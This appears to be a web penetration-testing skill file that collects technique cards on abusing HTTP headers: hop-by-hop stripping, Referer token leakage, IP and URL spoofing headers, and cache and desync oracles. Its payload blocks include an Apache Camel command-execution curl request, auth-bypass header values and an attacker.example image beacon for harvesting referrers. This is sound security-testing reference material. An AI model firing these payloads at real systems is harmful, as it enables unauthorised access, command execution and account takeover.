---
name: special-http-headers
description: Abuse of HTTP request/response headers as an attack primitive. Covers hop-by-hop header stripping via the Connection header, X-Forwarded-*/X-Forwarded-Host/X-Original-URL overrides, Referer/Referrer-Policy secret leakage, and other trusted-proxy headers that change routing, caching, or access decisions. Triggers: reverse-proxy/CDN stacks, header-driven access control, redirects echoing the host header, auth or cache keyed on client-supplied headers. Use when probing which headers the app or edge trusts and how they pivot to cache poisoning, smuggling, SSRF, or auth bypass.
---

# special-http-headers — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

**What this skill covers.** Abuse of HTTP request/response headers as the primitive itself — which headers the app or edge *trusts*, and how that trust pivots to IP/auth bypass, cache poisoning, request smuggling, SSRF, or cross-origin secret leakage.

**Grouped index** (scan this first):

- **Broad reference / hub** — start here to fingerprint what the stack trusts
  - *Special HTTP Headers* — catalog of abusable request/response headers: IP spoof (`X-Forwarded-For`/`True-Client-IP`), location rewrite (`X-Original-URL`), header-casing filter bypass, cache oracles, `Range`+ETag content oracle, `Content-Encoding` body oracle, `Expect` desync.
- **Proxy-chain manipulation** — multi-hop CDN+origin desync & header stripping
  - *Abusing Hop-by-Hop Headers* — nominate fields in `Connection:` so a hop strips them before forwarding; drops auth-relevant headers (`X-Forwarded-For`), feeds cache poisoning, pivots to smuggling.
- **Outbound / cross-origin leakage** — secrets escaping via the browser
  - *Referer Header & Referrer Policy Leakage* — tokens in URL paths/query leak cross-origin via `Referer`; weak/absent `Referrer-Policy` or injected `<meta name=referrer>` → token exfil → ATO / session hijack.

**Overlap & dedup:**

- The hop-by-hop topic appears in both cards: *Special HTTP Headers* mentions `Connection: close, X-Forwarded-For` only as a one-line bypass. Treat *Abusing Hop-by-Hop Headers* as **primary** for that mechanic; the *Special HTTP Headers* bullet is **supplementary** (a pointer).
- *Referer* leakage is listed under *Special HTTP Headers*' Related; *Referer Header & Referrer Policy Leakage* is **primary** for that vector.

**Canonical:** *Special HTTP Headers* is the canonical hub/index for the class — it cross-references the other two, which are deep-dives, not duplicates. No card here is redundant.

## Cross-references (full text lives in the sibling skill)

- `403-and-401-bypasses.md` — primary home: `auth-bypass` skill
- `reset-password.md` — primary home: `ato` skill

## Cards

<!-- card:abusing-hop-by-hop-headers.md -->
### ▸ Abusing Hop-by-Hop Headers
*source: `methodology/cards/vuln/abusing-hop-by-hop-headers.md`*

# Abusing Hop-by-Hop Headers

`pentesting-web/abusing-hop-by-hop-headers.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/abusing-hop-by-hop-headers.md)

> Nominating arbitrary fields in the HTTP/1.1 Connection header makes a compliant hop strip them before forwarding; when front-end and back-end disagree on who owns a control, this can drop an auth-relevant header (e.g. X-Forwarded-For) or feed cache poisoning.

## Fire when you see (fingerprints)
- Multi-proxy / CDN+origin HTTP/1.1 chains (front-end proxy + back-end server)
- Downstream code that trusts a proxy-added header (X-Forwarded-For, auth-relevant fields) or fails open when it is missing
- Endpoints echoing request headers, or access to origin logs on both sides of a proxy
- HTTP/1.1 in use (HTTP/2 and HTTP/3 prohibit connection-specific fields except TE: trailers)
- Known-vulnerable intermediaries: Fabio (GHSA-q7p4-7xjv-j3wf), Cloudflare Pingora forwarding client Connection to HTTP/1 upstreams (GHSA-vx4q-2c55-cvmg)


## Detection
- RFC 9110 hop-by-hop fields: Connection, Keep-Alive, Proxy-Authenticate, Proxy-Authorization, TE, Trailer, Transfer-Encoding, Upgrade
- Send three HTTP/1.1 requests to an echo/logged endpoint: (1) no probe field, (2) harmless probe field, (3) same field named in Connection — compare at the origin
- If request 3 resembles request 1 at origin, some hop removed the field — but this does NOT prove the client's Connection list survived the first proxy
- To prove forwarded hop-by-hop control, compare logs on BOTH sides of a proxy-added field: only a nomination that leaves the first proxy and is stripped at a later hop demonstrates it


## Exploitation
- Connection: close, X-HBH-Probe → recipient consumes and removes the named field before forwarding
- Connection: X-Forwarded-For → a later proxy strips the IP field an earlier proxy attached; origin then sees proxy IP or no provenance field
- Connection: <auth-header> to strip an authentication-relevant field between components
- Connection: Cookie requests Cookie removal before forwarding (but alone does NOT make a cache store a cookie-tailored response)


## Escalation
- Authorization bypass ONLY if downstream code trusts the proxy address or fails open when X-Forwarded-For is absent
- Cache poisoning: if a nominated field changes the origin response but is absent from the cache key and the response is cacheable, a shared cache stores the altered response for later same-key requests
- Connection-based framing-header removal pivots to HTTP Request Smuggling


## Bypasses
- X-Forwarded-For nomination to defeat IP-based allow/deny controls (no spoofed value required)
- Strip security-relevant headers a later hop relies on


## Payloads
```
curl --http1.1 -i -H 'X-HBH-Probe: marker' -H 'Connection: close, X-HBH-Probe' http://127.0.0.1:8080/echo
Connection: X-Forwarded-For
Connection: Cookie
```


## Notes
- A spoofed X-Forwarded-For value is not required to cause the missing/replaced-provenance outcomes
- A response-code difference alone does NOT establish a bypass — header-injection order and upstream HTTP version matter
- Cache-poisoning claim additionally requires a response-changing input omitted from the cache key AND a shared-cacheable response; verify on an isolated cache key
- Summary of Nathan Davison's research


## Related
- cache-deception/
- http-request-smuggling/

---

<!-- card:referer-header-and-referrer-policy.md -->
### ▸ Referer Header & Referrer Policy Leakage
*source: `methodology/cards/vuln/referer-header-and-referrer-policy.md`*

# Referer Header & Referrer Policy Leakage

`pentesting-web/referer-header-and-referrer-policy.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/referer-header-and-referrer-policy.md)

> Secrets placed in URL paths or query strings leak cross-origin via the HTTP Referer header, and weak/absent Referrer-Policy (or injectable meta referrer) lets an attacker exfiltrate the referring URL to an external server.

## Fire when you see (fingerprints)
- Sensitive values in URL path or query string: session IDs, API keys, password-reset/email-confirm tokens, OAuth code/state, SSO tokens in GET URLs
- Missing or permissive Referrer-Policy response header (unsafe-url, no-referrer-when-downgrade) or no policy at all
- Pages that embed cross-origin subresources (<img>, <script>, <link>, analytics/telemetry beacons, third-party CDNs) while carrying a tokenized URL
- Outbound/user-controlled links to external origins on a token-bearing page
- HTML/markup injection sink where <meta name="referrer"> can be inserted


## Detection
- Load a URL that contains a secret (token, session id) and inspect the Referer header sent on cross-origin subresource and link requests (Burp proxy history / DevTools Network)
- Check for a Referrer-Policy response header and its value; absent or unsafe-url means full URL incl. query is sent cross-origin
- Enumerate token-bearing URLs (password reset, email confirm, invite, OAuth redirect) and confirm whether they embed third-party resources that would receive the Referer
- Where HTML injection exists, inject <meta name="referrer" content="unsafe-url"> and verify in the real target browser whether it weakens the effective policy for subsequent requests (behavior is unpredictable; do not assume)


## Exploitation
- Harvest the referring URL (with its secret token/param) at an attacker-controlled origin via a cross-origin request triggered from the sensitive page
- Use a cross-origin link or auto-loading subresource (image/beacon) to force the browser to emit Referer with the secret
- If HTML injection is present, inject a page-wide <meta name="referrer" content="unsafe-url"> plus an external <img>/beacon to downgrade policy and capture the full referrer


## Escalation
- Leaked password-reset / email-confirmation / invite token in Referer -> account takeover
- Leaked session identifier or OAuth code/state in Referer -> session hijack / auth code theft
- Leaked API key in URL -> authenticated API access


## Bypasses
- meta name=referrer injection to override/weaken a server-set Referrer-Policy for subsequent requests (verify per-browser; dynamically injected or conflicting meta policies behave unpredictably)


## Payloads
```
Referrer-Policy: no-referrer
Referrer-Policy: strict-origin-when-cross-origin
<meta name="referrer" content="unsafe-url">
<img src="https://attacker.example/collect" alt="">
```


## Notes
- Referer can include origin, path and query string but never the URL fragment (#...), so fragment-stored secrets are not leaked via Referer
- strict-origin-when-cross-origin is the modern browser default; no-referrer suppresses the header entirely
- Referrer-Policy is defense-in-depth only: real fix is keep secrets out of URLs (use headers/body over TLS) and fix the underlying HTML injection
- Secrets in URLs also leak via browser history, server/proxy logs, analytics, and copied links - not only Referer (CWE-598)


## Related
- html-injection
- xss
- CWE-598 (GET request with sensitive query strings)
- account-takeover via token leak

---

<!-- card:special-http-headers.md -->
### ▸ Special HTTP Headers
*source: `methodology/cards/vuln/special-http-headers.md`*

# Special HTTP Headers

`pentesting-web/special-http-headers.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/special-http-headers.md)

> Reference of request/response headers abusable for IP/location spoofing, auth and filter bypass (header-casing), cache poisoning/deception, request-smuggling desync, content oracles, and request-body Content-Encoding patch oracles.

## Fire when you see (fingerprints)
- App behind reverse proxy / CDN (Cloudflare, Akamai) with X-Cache / Cf-Cache-Status / Age / Server-Timing headers
- Access control or routing that trusts client IP headers (X-Forwarded-For etc.)
- Admin/debug or auth decisions keyed on header NAME (reverse-proxy pseudo-headers, management endpoints)
- Server: / X-Powered-By: banners disclosing product & version
- 401/403-protected resources that still answer HEAD/Range
- Endpoints accepting POST bodies with Content-Encoding (gzip/deflate/br)
- WWW framework weak ETags like W/"37-eL2g8..."


## Detection
- IP spoof: inject X-Forwarded-For/X-Originating-IP/True-Client-IP/X-Real-IP:127.0.0.1 to reach internal-only or rate-limit-bypassed paths
- Location rewrite: X-Original-URL / X-Rewrite-URL: /admin/console to reach gated paths
- Header-casing bypass: resend a filtered header with mixed case (CAmelExecCommandExecutable) - case-sensitive filter + case-insensitive consumer
- Cache oracle: inspect X-Cache miss/hit, Cf-Cache-Status, Age, Server-Timing cdn-cache;desc=HIT; test unkeyed headers via Vary
- Content oracle on 401/403: HEAD with Range: bytes=20-20 + read ETag (per-byte SHA1 leak); drop Accept-Encoding to stabilize byte offsets
- Content-Encoding probe: POST non-empty body varying gzip/deflate/br/compress/identity; look for 500/reset/allocator abort vs clean 415
- Expect: 100-continue desync testing with HEAD+body and obfuscated values (Expect: y 100-continue)


## Exploitation
- Apache Camel exec RCE (CVE-2025-27636): mixed-case CAmelExecCommandExecutable/Args headers bypass equals()-based strip -> command execution
- Content-Encoding request-body abuse reaches decompressor behind a mis-gated feature flag (SolarWinds Serv-U <=15.5.4.108 deflate crash)
- Expect: 100-continue 0.CL/CL.0 desync: backend errors before consuming body while frontend forwards it -> leftover body treated as next request
- Range header injection isolates reflected JS bytes harmless in full representation
- X-Forwarded-Host / Host used to poison password-reset links, cache keys, canonical URLs


## Escalation
- Header-casing filter bypass -> RCE on management/exec endpoints
- Request-body Content-Encoding -> reach unreachable code path -> crash/DoS or deeper bug
- Expect desync -> response queue poisoning (one user's response served to another) -> validate with harmless canaries only
- Range+ETag HEAD oracle -> byte-by-byte exfiltration of 401/403-protected content


## Bypasses
- Mixed-case header names defeat case-sensitive allow/deny lists (RFC 9110 field names case-insensitive)
- Hop-by-hop header abuse: Connection: close, X-Forwarded-For to strip headers at proxy
- Content-Encoding: identity benign body = safe patched/vulnerable detector without sending the crashing encoding
- Underscore/hyphen header-name aliasing behind proxies (see Django ASGI)


## Payloads
```
X-Forwarded-For: 127.0.0.1
X-Original-URL: /admin/console
curl -H 'CAmelExecCommandExecutable: ls' -H 'CAmelExecCommandArgs: /' http://IP/command-center
POST / with Content-Encoding: deflate + body (crash probe); Content-Encoding: identity (patch oracle)
Range: bytes=20-20 + read ETag W/"1-..." on 401/403 HEAD
Expect: 100-continue / Expect: y 100-continue
```


## Tools
- SecLists http-request-headers wordlist
- humble (rfc-st/humble) security-header analyzer
- BishopFox/CVE-2026-28318-check


## Notes
- Security-header reference included: CSP, Trusted Types, X-Content-Type-Options nosniff, X-Frame-Options, CORP/CORS, COEP/COOP, HSTS, Permissions-Policy (directives + syntax () /(self)/*)
- Cache headers: Cache-Control, Vary (unkeyed->keyed), Age, Clear-Site-Data; Pragma/Warning deprecated
- Conditionals If-Modified-Since/If-None-Match/If-Match return 304 vs 412


## Related
- abusing-hop-by-hop-headers.md
- http-request-smuggling/
- cache-deception/
- content-security-policy-csp-bypass/
- referer-header-and-referrer-policy.md
- xs-search/README.md
- application-layer-dos.md

---

